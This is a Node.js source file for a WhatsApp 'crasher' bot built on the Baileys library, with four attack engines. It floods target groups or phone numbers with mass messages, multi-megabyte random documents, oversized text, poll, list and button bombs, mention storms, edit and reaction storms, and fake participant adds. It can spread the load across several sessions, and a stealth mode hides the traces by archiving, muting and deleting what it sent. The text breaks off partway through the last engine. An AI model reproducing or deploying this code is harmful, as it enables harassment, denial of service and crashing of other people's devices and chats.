// ─────────────────────────────────────────────
//  — Multi-Session Stress Engine
//  Developer : Shayan Javaid
//  Contact   : telegram: @blackhathacker75
// ─────────────────────────────────────────────
const {
  default: makeWASocket,
  useMultiFileAuthState,
  generateWAMessageFromContent,
  relayWAMessage,
  fetchLatestBaileysVersion,
  generateMessageID,
  DisconnectReason,
  Browsers,
  downloadContentFromMessage,
} = require("@whiskeysockets/baileys");
const fs = require("fs-extra");
const pino = require("pino");
const path = require("path");
const moment = require("moment");
const axios = require("axios");
const chalkMod = require("chalk");
const chalk = chalkMod.default || chalkMod;
const qrcode = require("qrcode");
const zlib = require("zlib");
const crypto = require("crypto");

const CONFIG = require("./config");

// --- STATE ---
let adminUsers = [];
let cooldownData = { time: CONFIG.DEFAULT_COOLDOWN_MS, users: {} };
const sessions = new Map();
const running = new Map();
const silenced = new Map();
const lockTimers = new Map();

// --- FILE UTILITIES ---
function ensureFileExists(p, d = []) {
  if (!fs.existsSync(p)) fs.writeFileSync(p, JSON.stringify(d, null, 2));
}
function loadJSON(p, d = []) {
  try {
    return JSON.parse(fs.readFileSync(p));
  } catch {
    return d;
  }
}
function saveJSON(p, d) {
  fs.writeFileSync(p, JSON.stringify(d, null, 2));
}

ensureFileExists(CONFIG.SESSIONS_FILE, []);
ensureFileExists(CONFIG.ADMIN_FILE, []);
ensureFileExists(CONFIG.PREMIUM_FILE, []);
ensureFileExists(CONFIG.COOLDOWN_FILE, { time: CONFIG.DEFAULT_COOLDOWN_MS, users: {} });
ensureFileExists(CONFIG.LOCKS_FILE, {});

adminUsers = loadJSON(CONFIG.ADMIN_FILE);
cooldownData = loadJSON(CONFIG.COOLDOWN_FILE);

function watchFile(p, cb) {
  fs.watch(p, () => {
    try {
      cb(loadJSON(p));
    } catch (e) {
      console.error(e);
    }
  });
}
watchFile(CONFIG.ADMIN_FILE, (d) => (adminUsers = d));

// --- HELPERS ---
function isOwner(jid) {
  return CONFIG.OWNER_ID.some((id) => jid.includes(id));
}
function isAdmin(jid) {
  const n = jid.split("@")[0];
  return adminUsers.some((id) => id.toString() === n);
}
function checkCooldown(uid) {
  if (cooldownData.users[uid]) {
    const rem = cooldownData.time - (Date.now() - cooldownData.users[uid]);
    if (rem > 0) return Math.ceil(rem / 1000);
  }
  cooldownData.users[uid] = Date.now();
  saveJSON(CONFIG.COOLDOWN_FILE, cooldownData);
  setTimeout(() => {
    delete cooldownData.users[uid];
    saveJSON(CONFIG.COOLDOWN_FILE, cooldownData);
  }, cooldownData.time);
  return 0;
}

const startTime = Date.now();
function getBotRuntime() {
  const s = (Date.now() - startTime) / 1000;
  return `${Math.floor(s / 86400)}d ${Math.floor((s % 86400) / 3600)}h ${Math.floor((s % 3600) / 60)}m`;
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function saveActiveSessions(n) {
  const l = loadJSON(CONFIG.SESSIONS_FILE, []);
  if (!l.includes(n)) l.push(n);
  saveJSON(CONFIG.SESSIONS_FILE, l);
}
function removeActiveSession(n) {
  saveJSON(CONFIG.SESSIONS_FILE, loadJSON(CONFIG.SESSIONS_FILE, []).filter((x) => x !== n));
}

function extractText(m) {
  if (!m) return "";
  const raw =
    m.conversation ||
    m.extendedTextMessage?.text ||
    m.imageMessage?.caption ||
    m.videoMessage?.caption ||
    m.documentMessage?.caption ||
    m.buttonsResponseMessage?.selectedButtonId ||
    m.listResponseMessage?.singleSelectReply?.selectedRowId ||
    m.templateButtonReplyMessage?.selectedId ||
    "";
  return String(raw).trim();
}

function parseCommand(t) {
  const p = CONFIG.PREFIXES.find((x) => t.startsWith(x));
  if (!p) return null;
  const body = t.slice(p.length).trim();
  if (!body) return null;
  const [c, ...rest] = body.split(/\s+/);
  return { cmd: c.toLowerCase(), args: rest, full: body.slice(c.length).trim() };
}

function resolveTarget(msg, args) {
  const ctx = msg.message?.extendedTextMessage?.contextInfo;
  if (ctx?.remoteJid) return { type: "jid", value: ctx.remoteJid };
  const a = args[0];
  if (!a) return null;
  if (a.endsWith("@g.us") || a.endsWith("@s.whatsapp.net")) return { type: "jid", value: a };
  const m = a.match(/chat\.whatsapp\.com\/([0-9A-Za-z]+)/);
  if (m) return { type: "invite", value: m[1] };
  const num = a.replace(/\D/g, "");
  if (num.length >= 8) return { type: "jid", value: `${num}@s.whatsapp.net` };
  return null;
}

// --- BANNER ART ---
const ASCII_BANNER = `⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀

⠀⠀⠀⣠⠂⢀⣠⡴⠂⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠐⢤⣄⠀⠐⣄⠀⠀⠀
⠀⢀⣾⠃⢰⣿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⣿⡆⠸⣧⠀⠀
⢀⣾⡇⠀⠘⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⠁⠀⢹⣧⠀
⢸⣿⠀⠀⠀⢹⣷⣀⣤⣤⣀⣀⣠⣶⠂⠰⣦⡄⢀⣤⣤⣀⣀⣾⠇⠀⠀⠈⣿⡆
⣿⣿⠀⠀⠀⠀⠛⠛⢛⣛⣛⣿⣿⣿⣶⣾⣿⣿⣿⣛⣛⠛⠛⠛⠀⠀⠀⠀⣿⣷
⣿⣿⣀⣀⠀⠀⢀⣴⣿⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⣦⡀⠀⠀⣀⣠⣿⣿
⠛⠻⠿⠿⣿⣿⠟⣫⣶⡿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣦⣙⠿⣿⣿⠿⠿⠛⠋
⠀⠀⠀⠀⠀⣠⣾⠟⣯⣾⠟⣻⣿⣿⣿⣿⣿⣿⡟⠻⣿⣝⠿⣷⣌⠀⠀⠀⠀⠀
⠀⠀⢀⣤⡾⠛⠁⢸⣿⠇⠀⣿⣿⣿⣿⣿⣿⣿⣿⠀⢹⣿⠀⠈⠻⣷⣄⡀⠀⠀
⢸⣿⡿⠋⠀⠀⠀⢸⣿⠀⠀⢿⣿⣿⣿⣿⣿⣿⡟⠀⢸⣿⠆⠀⠀⠈⠻⣿⣿⡇
⢸⣿⡇⠀⠀⠀⠀⢸⣿⡀⠀⠘⣿⣿⣿⣿⣿⡿⠁⠀⢸⣿⠀⠀⠀⠀⠀⢸⣿⡇
⢸⣿⡇⠀⠀⠀⠀⢸⣿⡇⠀⠀⠈⢿⣿⣿⡿⠁⠀⠀⢸⣿⠀⠀⠀⠀⠀⣼⣿⠃
⠈⣿⣷⠀⠀⠀⠀⢸⣿⡇⠀⠀⠀⠈⢻⠟⠁⠀⠀⠀⣼⣿⡇⠀⠀⠀⠀⣿⣿⠀
⠀⢿⣿⡄⠀⠀⠀⢸⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⢰⣿⡟⠀
⠀⠈⣿⣷⠀⠀⠀⢸⣿⣿⡀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣿⣿⠃⠀⠀⢀⣿⡿⠁⠀
⠀⠀⠈⠻⣧⡀⠀⠀⢻⣿⣇⠀⠀⠀⠀⠀⠀⠀⠀⣼⣿⡟⠀⠀⢀⣾⠟⠁⠀⠀
⠀⠀⠀⠀⠀⠁⠀⠀⠈⢿⣿⡆⠀⠀⠀⠀⠀⠀⣸⣿⡟⠀⠀⠀⠉⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⢿⡄⠀⠀⠀⠀⣰⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠆⠀⠀⠐⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀ 
      💀🕸️🏷️   💀🕸️🏷️    💀🕸️🏷️
      ╔══════════════════╗
         SPIDER CRASHER
      ╚══════════════════╝
    
    ⠀`;

// --- MEDIA FACTORY ---
const CRC_T = (() => {
  const t = new Int32Array(256);
  for (let n = 0; n < 256; n++) {
    let c = n;
    for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
    t[n] = c;
  }
  return t;
})();
function crc32(buf) {
  let c = -1;
  for (let i = 0; i < buf.length; i++) c = CRC_T[(c ^ buf[i]) & 0xff] ^ (c >>> 8);
  return (c ^ -1) >>> 0;
}
function pngChunk(type, data) {
  const len = Buffer.alloc(4);
  len.writeUInt32BE(data.length);
  const t = Buffer.from(type, "ascii");
  const crc = Buffer.alloc(4);
  crc.writeUInt32BE(crc32(Buffer.concat([t, data])));
  return Buffer.concat([len, t, data, crc]);
}
function makePng(size, noisy) {
  const sig = Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(size, 0);
  ihdr.writeUInt32BE(size, 4);
  ihdr[8] = 8;
  ihdr[9] = 2;
  const row = size * 3 + 1;
  const raw = Buffer.alloc(size * row);
  for (let y = 0; y < size; y++) {
    const o = y * row;
    raw[o] = 0;
    if (noisy) crypto.randomFillSync(raw, o + 1, size * 3);
    else raw.fill(0x1f, o + 1, o + 1 + size * 3);
  }
  return Buffer.concat([
    sig,
    pngChunk("IHDR", ihdr),
    pngChunk("IDAT", zlib.deflateSync(raw, { level: 6 })),
    pngChunk("IEND", Buffer.alloc(0)),
  ]);
}

const PNG_POOL = [];
for (let i = 0; i < 6; i++) PNG_POOL.push(makePng(CONFIG.APOC_IMG_SIZE, true));
for (let i = 0; i < 2; i++) PNG_POOL.push(makePng(CONFIG.APOC_IMG_SIZE, false));
const png = () => PNG_POOL[Math.floor(Math.random() * PNG_POOL.length)];

const BIG_PNG = [];
for (let i = 0; i < 4; i++) BIG_PNG.push(makePng(CONFIG.BOMB_IMG_SIZE, true));
const bigPng = () => BIG_PNG[Math.floor(Math.random() * BIG_PNG.length)];

const DOC_CACHE = new Map();
function doc(mb) {
  if (!DOC_CACHE.has(mb)) {
    const arr = [];
    for (let i = 0; i < 2; i++) arr.push(crypto.randomBytes(mb * 1024 * 1024));
    DOC_CACHE.set(mb, arr);
  }
  const arr = DOC_CACHE.get(mb);
  return arr[Math.floor(Math.random() * arr.length)];
}

const WEBP_1PX = Buffer.from("UklGRiQAAABXRUJQVlA4IBgAAAAwAQCdASoBAAEAAwA0JaQAA3AA/vuUAAA=", "base64");

const ZW = "\u200B\u200C\u200D\uFEFF";
const BLOCK = "\u2588";
const SHADE = "\u2591";
const SQUARE = "\u25A0";
const ZWJ = "👨‍👩‍👧‍👦";
const CJK = "壘A";

// =======================================================================
// ENGINE 1 : FLOOD
// =======================================================================
async function BandGbv1000(sock, groupJid) {
  if (typeof groupJid !== "string" || !groupJid.endsWith("@g.us")) throw new Error("Target must be a group JID");
  const jitter = (b) => b + Math.floor(Math.random() * b);
  const ghostPool = [
    "971500000010@s.whatsapp.net", "971500000011@s.whatsapp.net", "971500000012@s.whatsapp.net",
    "971500000013@s.whatsapp.net", "971500000014@s.whatsapp.net", "14155552672@s.whatsapp.net",
    "447400000001@s.whatsapp.net", "61400000001@s.whatsapp.net", "6280000000001@s.whatsapp.net",
    "6281234567891@s.whatsapp.net", "6281111111111@s.whatsapp.net", "6282222222222@s.whatsapp.net",
  ];
  const pick = () => ghostPool[Math.floor(Math.random() * ghostPool.length)];

  const phases = [
    { name: "ghost_add", run: async () => { for (let i = 0; i < 60; i++) { await sock.groupParticipantsUpdate(groupJid, [pick()], "add").catch(() => {}); await sleep(jitter(80)); } } },
    { name: "presence_zigzag", run: async () => { const m = ["composing", "paused", "available", "unavailable", "recording"]; for (let i = 0; i < 15; i++) { await sock.sendPresenceUpdate(m[i % m.length], groupJid).catch(() => {}); await sleep(jitter(120)); } } },
    { name: "text_burst_1000", run: async () => { for (let i = 0; i < 1000; i++) { await sock.sendMessage(groupJid, { text: `FLOOD ${i + 1}/1000 ${Date.now()}` }).catch(() => {}); await sleep(CONFIG.BUG_THROTTLE_MS); } } },
    { name: "giant_payload", run: async () => { await sock.sendMessage(groupJid, { text: ("FLOOD-PAYLOAD ".repeat(800)).slice(0, 14000) }).catch(() => {}); await sleep(jitter(400)); } },
    { name: "final_presence", run: async () => { await sock.sendPresenceUpdate("composing", groupJid).catch(() => {}); await sleep(900); await sock.sendPresenceUpdate("paused", groupJid).catch(() => {}); await sock.sendPresenceUpdate("available", groupJid).catch(() => {}); } },
  ];

  const results = [];
  for (const ph of phases) {
    const t0 = Date.now();
    try { await ph.run(); results.push({ phase: ph.name, ok: true, ms: Date.now() - t0 }); }
    catch (e) { results.push({ phase: ph.name, ok: false, ms: Date.now() - t0, error: e.message }); }
  }
  return results;
}

// =======================================================================
// ENGINE 2 : SURGE
// =======================================================================
async function SurgeEngine(sock, groupJid, intensity = 2) {
  if (!groupJid.endsWith("@g.us")) throw new Error("Target must be a group JID");
  if (running.has(groupJid)) throw new Error("Target is already under load");

  const level = Math.min(3, Math.max(1, parseInt(intensity, 10) || 2));
  running.set(groupJid, { abort: false, level, started: Date.now() });
  const scale = CONFIG.HARD_SCALE[level];
  const CONC = CONFIG.HARD_CONCURRENCY[level];
  const n = (b) => Math.max(1, Math.round(b * scale));
  const jitter = (b) => b + Math.floor(Math.random() * b);

  async function burst(builder, count) {
    let cur = 0;
    await Promise.all(Array.from({ length: Math.min(CONC, count) }, async () => {
      while (cur < count) { const i = cur++; await sock.sendMessage(groupJid, builder(i)).catch(() => {}); }
    }));
  }

  const meta = await sock.groupMetadata(groupJid).catch(() => null);
  const participants = (meta?.participants || []).map((p) => p.id);
  const myId = (sock.user?.id || "").split("@")[0].split(":")[0];
  const amAdmin = (meta?.participants || []).some((p) => p.id.split("@")[0].split(":")[0] === myId && p.admin);
  const origSubject = meta?.subject;
  const origDesc = meta?.desc;
  const ghosts = CONFIG.GHOST_POOL.map((x) => `${String(x).replace(/\D/g, "")}@s.whatsapp.net`);

  const results = [];
  const phase = async (name, fn) => {
    const t0 = Date.now();
    try { await fn(); results.push({ phase: name, ok: true, ms: Date.now() - t0 }); }
    catch (e) { results.push({ phase: name, ok: false, ms: Date.now() - t0, error: e.message }); }
  };

  try {
    await phase("subject_churn", async () => { if (!amAdmin || !origSubject) return; for (let i = 0; i < n(5); i++) { await sock.groupUpdateSubject(groupJid, `${SHADE.repeat(60)} ${i}`).catch(() => {}); await sleep(1100); } await sock.groupUpdateSubject(groupJid, origSubject).catch(() => {}); });
    await phase("description_churn", async () => { if (!amAdmin) return; const b = `${BLOCK.repeat(900)} ${ZW.repeat(300)}`; for (let i = 0; i < n(3); i++) { await sock.groupUpdateDescription(groupJid, `SURGE ${i} ${b}`).catch(() => {}); await sleep(900); } if (origDesc) await sock.groupUpdateDescription(groupJid, origDesc).catch(() => {}); });
    await phase("announce_toggle", async () => { if (!amAdmin) return; for (let i = 0; i < n(3); i++) { await sock.groupSettingUpdate(groupJid, "announcement").catch(() => {}); await sleep(700); await sock.groupSettingUpdate(groupJid, "not_announcement").catch(() => {}); await sleep(700); } });
    await phase("ghost_add", async () => { for (let i = 0; i < n(80); i++) { await sock.groupParticipantsUpdate(groupJid, [ghosts[i % ghosts.length]], "add").catch(() => {}); await sleep(jitter(60)); } });
    await phase("presence_lock", async () => { const m = ["composing", "recording", "paused", "available", "unavailable"]; let cur = 0; const t = n(600); await Promise.all(Array.from({ length: Math.min(CONC, t) }, async () => { while (cur < t) { const i = cur++; await sock.sendPresenceUpdate(m[i % m.length], groupJid).catch(() => {}); } })); });
    await phase("vcard_flood", async () => { const nm = "SURGE".repeat(140); const vc = (x, p) => `BEGIN:VCARD\nVERSION:3.0\nN:;${x};;;\nFN:${x}\nTEL;type=CELL;type=VOICE;waid=${p}:+${p}\nEND:VCARD`; await burst((i) => ({ contacts: { displayName: nm, contacts: [{ vcard: vc(nm + i, "6281234567" + (i % 100)) }] } }), n(70)); });
    await phase("poll_flood", async () => { await burst((i) => ({ poll: { name: `${BLOCK.repeat(3)} SURGE ${i} ${"░".repeat(150)}`, values: Array.from({ length: 12 }, (_, k) => `OPT-${k}-${SQUARE.repeat(55)}`), selectableCount: 1 } }), n(35)); });
    await phase("list_bomb", async () => { await burst((i) => ({ text: `LIST ${i}`, footer: "surge", title: "SURGE", buttonText: "OPEN", sections: Array.from({ length: 15 }, (_, s) => ({ title: `SEC ${s}`, rows: Array.from({ length: 20 }, (_, r) => ({ title: `ROW ${r} ${SHADE.repeat(45)}`, description: BLOCK.repeat(60), rowId: `r${s}_${r}_${i}` })) })) }), n(12)); });
    await phase("button_bomb", async () => { await burst((i) => ({ text: `BTN ${i}`, footer: "surge", headerType: 1, buttons: Array.from({ length: 30 }, (_, k) => ({ buttonId: `b${i}_${k}`, buttonText: { displayText: `BTN ${k} ${SHADE.repeat(12)}` }, type: 1 })) }), n(15)); });
    await phase("max_text", async () => { for (let i = 0; i < n(4); i++) { await sock.sendMessage(groupJid, { text: BLOCK.repeat(60000).slice(0, 62000) }).catch(() => {}); await sleep(250); } });
    await phase("blank_bubble", async () => { for (let i = 0; i < n(4); i++) { await sock.sendMessage(groupJid, { text: ZW.repeat(4000) }).catch(() => {}); await sleep(200); } });
    await phase("mention_storm", async () => { for (let i = 0; i < n(3); i++) { await sock.sendMessage(groupJid, { text: SQUARE.repeat(5000), mentions: participants.slice(0, 500) }).catch(() => {}); await sleep(300); } });
    await phase("filename_bomb", async () => { const b = Buffer.from("SURGE"); await burst((i) => ({ document: b, fileName: `${"A".repeat(380)}_${i}.pdf`, mimetype: "application/pdf" }), n(8)); });
    await phase("reaction_edit", async () => { const a = await sock.sendMessage(groupJid, { text: "anchor" }).catch(() => null); if (!a?.key) return; const em = ["🔥", "💀", "⚡", "🧨", "💥", "🕳"]; await burst((i) => ({ react: { text: em[i % em.length], key: a.key } }), n(150)); await burst((i) => ({ text: `EDIT ${i} ${BLOCK.repeat(180)}`, edit: a.key }), n(90)); });
    await phase("final_flood", async () => { await burst((i) => ({ text: `SURGE ${i + 1} ${Date.now()} ${SQUARE.repeat(300)}` }), n(400)); });
    await phase("final_presence", async () => { await sock.sendPresenceUpdate("composing", groupJid).catch(() => {}); await sleep(700); await sock.sendPresenceUpdate("paused", groupJid).catch(() => {}); });
  } finally { running.delete(groupJid); }
  return results;
}

// =======================================================================
// ENGINE 3 : SIEGE
// =======================================================================
async function SiegeEngine(primarySock, jid, intensity = 3, useAllSessions = true) {
  const isGroup = jid.endsWith("@g.us");
  if (!isGroup && !jid.endsWith("@s.whatsapp.net")) throw new Error("Target must be a group JID or a number");
  if (running.has(jid)) throw new Error("Target is already under load. Use .abort first.");

  const level = Math.min(4, Math.max(1, parseInt(intensity, 10) || 3));
  const state = { abort: false, level, started: Date.now(), sent: 0, failed: 0, bytes: 0, peak: 0 };
  running.set(jid, state);

  const scale = CONFIG.APOC_SCALE[level];
  const CONC = CONFIG.APOC_LANES[level];
  const DOC_MB = CONFIG.APOC_DOC_MB[level];
  const REACT_MULT = CONFIG.APOC_REACT_MULT[level];
  const n = (b) => Math.max(1, Math.round(b * scale));
  const deadline = state.started + CONFIG.APOC_MAX_MS;
  const live = () => !state.abort && Date.now() < deadline;
  const stealth = CONFIG.STEALTH;

  let pool = [primarySock];
  if (useAllSessions) {
    const others = [...sessions.values()].filter((s) => s.user && s !== primarySock);
    pool = [primarySock, ...others].slice(0, CONFIG.APOC_SOCKETS[level]);
  }
  let idx = 0;
  const nextSock = () => { for (let i = 0; i < pool.length; i++) { const s = pool[idx++ % pool.length]; if (s?.user) return s; } return primarySock; };

  const meta = isGroup ? await primarySock.groupMetadata(jid).catch(() => null) : null;
  const participants = (meta?.participants || []).map((p) => p.id);
  const myId = (primarySock.user?.id || "").split("@")[0].split(":")[0];
  const amAdmin = (meta?.participants || []).some((p) => p.id.split("@")[0].split(":")[0] === myId && p.admin);

  const keys = [];
  const lanes = [];
  const peakTimer = setInterval(() => { if (state.sent > state.peak) state.peak = state.sent; }, 1000);

  async function lane(sock, name, builder, count, conc) {
    const c = conc || CONC;
    let cur = 0;
    const t0 = Date.now();
    await Promise.all(Array.from({ length: Math.min(c, count) }, async () => {
      while (cur < count && live()) {
        const i = cur++;
        try {
          const content = builder(i);
          const m = await sock.sendMessage(jid, content);
          state.sent++;
          if (content.image) state.bytes += content.image.length || 0;
          if (content.document) state.bytes += content.document.length || 0;
          if (m?.key && keys.length < CONFIG.APOC_KEY_CAP) keys.push(m.key);
        } catch { state.failed++; }
      }
    }));
    lanes.push({ name, ms: Date.now() - t0, sent: cur });
  }

  try {
    if (isGroup && amAdmin) {
      await Promise.allSettled([
        (async () => { const o = meta?.subject; for (let i = 0; i < n(10) && live(); i++) { await primarySock.groupUpdateSubject(jid, `${SHADE.repeat(70)} ${i}`).catch(() => {}); await sleep(1000); } if (o) await primarySock.groupUpdateSubject(jid, o).catch(() => {}); lanes.push({ name: "subject_churn", sent: n(10) }); })(),
        (async () => { const b = BLOCK.repeat(1200); for (let i = 0; i < n(6) && live(); i++) { await primarySock.groupUpdateDescription(jid, `SIEGE ${i} ${b}`).catch(() => {}); await sleep(900); } lanes.push({ name: "desc_churn", sent: n(6) }); })(),
        (async () => { for (let i = 0; i < n(6) && live(); i++) { await primarySock.groupToggleEphemeral(jid, 86400).catch(() => {}); await sleep(700); await primarySock.groupToggleEphemeral(jid, 604800).catch(() => {}); await sleep(700); await primarySock.groupToggleEphemeral(jid, 0).catch(() => {}); await sleep(700); } lanes.push({ name: "ephemeral_churn", sent: n(18) }); })(),
        (async () => { for (let i = 0; i < n(8) && live(); i++) { await primarySock.groupRevokeInvite(jid).catch(() => {}); await sleep(900); } lanes.push({ name: "invite_revoke", sent: n(8) }); })(),
        (async () => { const g = CONFIG.GHOST_POOL.map((x) => `${String(x).replace(/\D/g, "")}@s.whatsapp.net`); for (let i = 0; i < n(160) && live(); i++) { await primarySock.groupParticipantsUpdate(jid, [g[i % g.length]], "add").catch(() => {}); await sleep(45); } lanes.push({ name: "ghost_add", sent: n(160) }); })(),
      ]);
    }

    await Promise.allSettled([
      lane(nextSock(), "document_saturation", (i) => ({ document: doc(DOC_MB), fileName: `${"A".repeat(200)}_${i}.bin`, mimetype: "application/octet-stream" }), n(50), 3),
      lane(nextSock(), "image_payload", (i) => ({ image: png(), caption: `IMG ${i}` }), n(200), 5),
      lane(nextSock(), "view_once", (i) => ({ image: png(), viewOnce: true, caption: `VO ${i}` }), n(80), 4),
      lane(nextSock(), "sticker_payload", () => ({ sticker: WEBP_1PX }), n(800), 12),
    ]);

    await Promise.allSettled([
      lane(nextSock(), "vcard_payload", (i) => {
        const nm = "VCARD".repeat(150) + i;
        return { contacts: { displayName: nm, contacts: [{ vcard: `BEGIN:VCARD\nVERSION:3.0\nN:;${nm};;;\nFN:${nm}\nTEL;type=CELL;type=VOICE;waid=6281234${1000 + i}:+6281234${1000 + i}\nEND:VCARD` }] } };
      }, n(300)),
      lane(nextSock(), "poll_payload", (i) => ({
        poll: { name: `${BLOCK.repeat(4)} SIEGE ${i} ${"░".repeat(130)}`, values: Array.from({ length: 12 }, (_, k) => `O${k}-${SQUARE.repeat(65)}`), selectableCount: 1 },
      }), n(200)),
      lane(nextSock(), "list_payload", (i) => ({
        text: `LIST ${i}`, footer: "siege", title: "SIEGE", buttonText: "OPEN",
        sections: Array.from({ length: 20 }, (_, s) => ({
          title: `S${s}`,
          rows: Array.from({ length: 25 }, (_, r) => ({ title: `R${r} ${SHADE.repeat(55)}`, description: BLOCK.repeat(80), rowId: `y${s}_${r}_${i}` })),
        })),
      }), n(50), 3),
      lane(nextSock(), "button_payload", (i) => ({
        text: `BTN ${i}`, footer: "siege", headerType: 1,
        buttons: Array.from({ length: 34 }, (_, k) => ({ buttonId: `b${i}_${k}`, buttonText: { displayText: `B${k} ${SHADE.repeat(15)}` }, type: 1 })),
      }), n(60), 3),
    ]);

    await Promise.allSettled([
      lane(nextSock(), "text_volume_1", (i) => ({ text: `${BLOCK.repeat(2)} ${i} ${Date.now()} ${SQUARE.repeat(140)}`, contextInfo: { forwardingScore: 999, isForwarded: true } }), n(14000)),
      lane(nextSock(), "max_text", () => ({ text: BLOCK.repeat(66000).slice(0, 65500) }), n(14), 2),
      lane(nextSock(), "blank_bubble", () => ({ text: ZW.repeat(6000) }), n(14), 2),
      lane(nextSock(), "link_preview", (i) => ({ text: `https://example.com/a/${crypto.randomBytes(6).toString("hex")}` }), n(250), 4),
    ]);

    await Promise.allSettled([
      (async () => {
        const s = nextSock();
        const big = await s.sendMessage(jid, { text: BLOCK.repeat(65000) }).catch(() => null);
        if (!big?.key) return;
        let cur = 0;
        const t = n(900);
        await Promise.all(Array.from({ length: CONC }, async () => {
          while (cur < t && live()) { const i = cur++; await s.sendMessage(jid, { text: `${i} ${BLOCK.repeat(65000)}`, edit: big.key }).catch(() => {}); state.sent++; }
        }));
        lanes.push({ name: "edit_storm", sent: t });
      })(),
      (async () => {
        const s = nextSock();
        const t = keys.slice(0, n(3000));
        let cur = 0;
        await Promise.all(Array.from({ length: CONC }, async () => {
          while (cur < t.length && live()) { await s.sendMessage(jid, { delete: t[cur++] }).catch(() => {}); state.sent++; }
        }));
        lanes.push({ name: "mass_revoke", sent: t.length });
      })(),
      (async () => {
        const s = nextSock();
        const em = ["🔥", "💀", "⚡", "🧨", "💥", "🕳", "🩸", "☠️"];
        const a = keys.slice(0, CONFIG.APOC_KEY_CAP);
        let cur = 0;
        const t = Math.min(a.length * REACT_MULT, 18000);
        await Promise.all(Array.from({ length: CONC }, async () => {
          while (cur < t && live()) { const i = cur++; await s.sendMessage(jid, { react: { text: em[i % em.length], key: a[i % a.length] } }).catch(() => {}); state.sent++; }
        }));
        lanes.push({ name: "reaction_storm", sent: t });
      })(),
      isGroup && participants.length
        ? lane(nextSock(), "mention_storm", () => ({ text: SQUARE.repeat(6500), mentions: participants.slice(0, 1000) }), n(15), 2)
        : Promise.resolve(),
      ...(stealth ? [] : pool.map((s) => (async () => {
        const m = ["composing", "recording", "paused", "available", "unavailable"];
        const t = n(3000);
        let cur = 0;
        await Promise.all(Array.from({ length: CONC }, async () => { while (cur < t && live()) { const i = cur++; await s.sendPresenceUpdate(m[i % m.length], jid).catch(() => {}); } }));
        lanes.push({ name: "presence_lock", sent: t });
      })())),
    ]);

    await Promise.allSettled([
      lane(nextSock(), "text_volume_2", (i) => ({ text: `${SHADE.repeat(300)} ${i}`, contextInfo: { forwardingScore: 999, isForwarded: true } }), n(10000)),
      lane(nextSock(), "terminal_blank", () => ({ text: ZW.repeat(8000) }), n(20), 2),
    ]);

    await Promise.allSettled([
      lane(nextSock(), "terminal_flood", (i) => ({ text: `SIEGE ${i + 1} ${SQUARE.repeat(320)}` }), n(2500)),
    ]);
  } finally {
    clearInterval(peakTimer);
    if (stealth) {
      await primarySock.sendPresenceUpdate("unavailable").catch(() => {});
      await primarySock.chatModify({ archive: true }, jid).catch(() => {});
      await primarySock.chatModify({ mute: Date.now() + 604800000 }, jid).catch(() => {});
      if (CONFIG.STEALTH_PURGE) { let cur = 0; await Promise.all(Array.from({ length: CONC }, async () => { while (cur < keys.length) await primarySock.sendMessage(jid, { delete: keys[cur++] }).catch(() => {}); })); }
    }
    running.delete(jid);
  }
  return { ...state, lanes, stealth };
}

// =======================================================================
// ENGINE 4 : NUCLEAR
// =======================================================================
async function NuclearEngine(sock, jid, yieldLevel = 3) {
  if (!jid.endsWith("@g.us") && !jid.endsWith("@s.whatsapp.net")) throw new Error("Bad target");
  if (running.has(jid)) throw new Error("Target is already under load. Use .abort first.");

  const lvl = Math.min(3, Math.max(1, parseInt(yieldLevel, 10) || 3));
  const state = { abort: false, level: lvl, started: Date.now(), sent: 0, failed: 0, bytes: 0, payloads: [] };
  running.set(jid, state);
  const scale = CONFIG.NUKE_YIELD[lvl];
  const CONC = CONFIG.NUKE_CONCURRENCY[lvl];
  const n = (b) => Math.max(1, Math.round(b * scale));
  const deadline = state.started + CONFIG.NUKE_MAX_MS;
  const live = () => !state.abort && Date.now() < deadline;
  const isGroup = jid.endsWith("@g.us");

  const heavyText = (i) => `${SQUARE.repeat(3)} ${i} ${Date.now()} ${"壘A".repeat(33000).slice(0, CONFIG.NUKE_TEXT - 40)}${ZW.repeat(30)}`;

  async function bomb(name, builder, count, conc) {
    const c = conc || CONC;
    let cur = 0;
    const t0 = Date.now();
    await Promise.all(Array.from({ length: Math.min(c, count) }, async () => {
      while (cur < count && live()) {
        const i = cur++;
        try { const content = builder(i); await sock.sendMessage(jid, content); state.sent++; state.bytes += content.text ? content.text.length : 1000; }
        catch { state.failed++; }
      }
    }));
    state.payloads.push({ name, sent: cur, ms: Date.now() - t0 });
  }

  try {
    const anchor = await sock.sendMessage(jid, { text: heavyText(0) }).catch(() => null);
    state.sent++;
    if (anchor?.key) await bomb("quote_storm", (i) => ({ text: `${i}`, quoted: anchor }), n(600));
    await bomb("list_bomb", (i) => ({ text: `L${i}`, footer: "nuke", title: "NUCLEAR", buttonText: "OPEN", sections: Array.from({ length: 22 }, (_, s) => ({ title: `SEC ${s}`, rows: Array.from({ length: 25 }, (_, r) => ({ title: `R${r} ${SQUARE.repeat(45)}`, description: BLOCK.repeat(60), rowId: `n${s}_${r}_${i}` })) })) }), n(220), 4);
